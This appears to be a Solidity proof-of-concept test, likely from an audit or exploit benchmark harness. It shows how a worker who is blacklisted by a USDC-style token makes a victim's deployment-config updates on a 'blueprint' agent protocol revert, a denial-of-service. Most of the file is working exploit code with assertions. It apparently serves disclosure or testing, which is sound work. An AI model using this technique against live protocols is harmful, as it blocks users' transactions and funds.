// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract BlacklistUSDC_9120_L00_r1 {
    mapping(address => uint256) private _balances;
    mapping(address => mapping(address => uint256)) private _allowances;
    mapping(address => bool) public blacklisted;
    uint256 private _totalSupply;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    function blacklist(address a) public {
        blacklisted[a] = true;
    }

    function mint(address to, uint256 amount) public {
        _balances[to] += amount;
        _totalSupply += amount;
        emit Transfer(address(0), to, amount);
    }

    function totalSupply() public view returns (uint256) {
        return _totalSupply;
    }

    function balanceOf(address account) public view returns (uint256) {
        return _balances[account];
    }

    function allowance(address owner, address spender) public view returns (uint256) {
        return _allowances[owner][spender];
    }

    function approve(address spender, uint256 amount) public returns (bool) {
        _allowances[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transfer(address recipient, uint256 amount) public returns (bool) {
        require(_balances[msg.sender] >= amount, "balance");
        _balances[msg.sender] -= amount;
        _balances[recipient] += amount;
        emit Transfer(msg.sender, recipient, amount);
        return true;
    }

    function transferFrom(address sender, address recipient, uint256 amount) public returns (bool) {
        require(!blacklisted[sender] && !blacklisted[recipient], "USDC: blacklisted");
        require(_balances[sender] >= amount, "balance");
        require(_allowances[sender][msg.sender] >= amount, "allowance");
        _balances[sender] -= amount;
        _balances[recipient] += amount;
        _allowances[sender][msg.sender] -= amount;
        emit Transfer(sender, recipient, amount);
        return true;
    }
}

contract Exploit_9120_L00_r1 is ExhibitHarness {
    BlacklistUSDC_9120_L00_r1 internal token;
    address internal victim = address(0xB0B);
    address internal attacker = address(0xA11CE);
    address internal worker2 = address(0xC0FFEE);

    function exploit() internal override {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        token = new BlacklistUSDC_9120_L00_r1();
        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 10e6);
        blueprint.setUpdateCreateAgentTokenCost(address(token), 5e6);

        token.mint(victim, 100e6);
        vm.prank(victim);
        token.approve(address(blueprint), type(uint256).max);

        // First request: legitimate worker picks up, victim updates successfully.
        bytes32 pid1 = keccak256("project1");
        bytes32 rid1 = _createAgent(victim, pid1);
        _pickup(worker2, pid1, rid1);

        bytes memory data1 = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(token), pid1, rid1, "config1"
        );
        vm.prank(victim);
        (bool okBefore, ) = _probe("updateConfig", address(blueprint), data1);
        assertTrue(okBefore, "before probe failed");

        // Second request: attacker picks up, then gets blacklisted.
        bytes32 pid2 = keccak256("project2");
        bytes32 rid2 = _createAgent(victim, pid2);

        vm.prank(attacker);
        blueprint.setWorkerPublicKey("attackerKey");
        _pickup(attacker, pid2, rid2);

        token.blacklist(attacker);

        bytes memory data2 = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(token), pid2, rid2, "config2"
        );
        vm.prank(victim);
        (bool okAfter, ) = _probe("updateConfig", address(blueprint), data2);
        assertFalse(okAfter, "after probe should fail");
    }

    function _createAgent(address user, bytes32 pid) private returns (bytes32 rid) {
        vm.prank(user);
        rid = blueprint.createAgentWithToken(pid, "proposal", dummyAddress, "https://server", address(token));
    }

    function _pickup(address worker, bytes32 pid, bytes32 rid) private {
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, rid);
    }
}
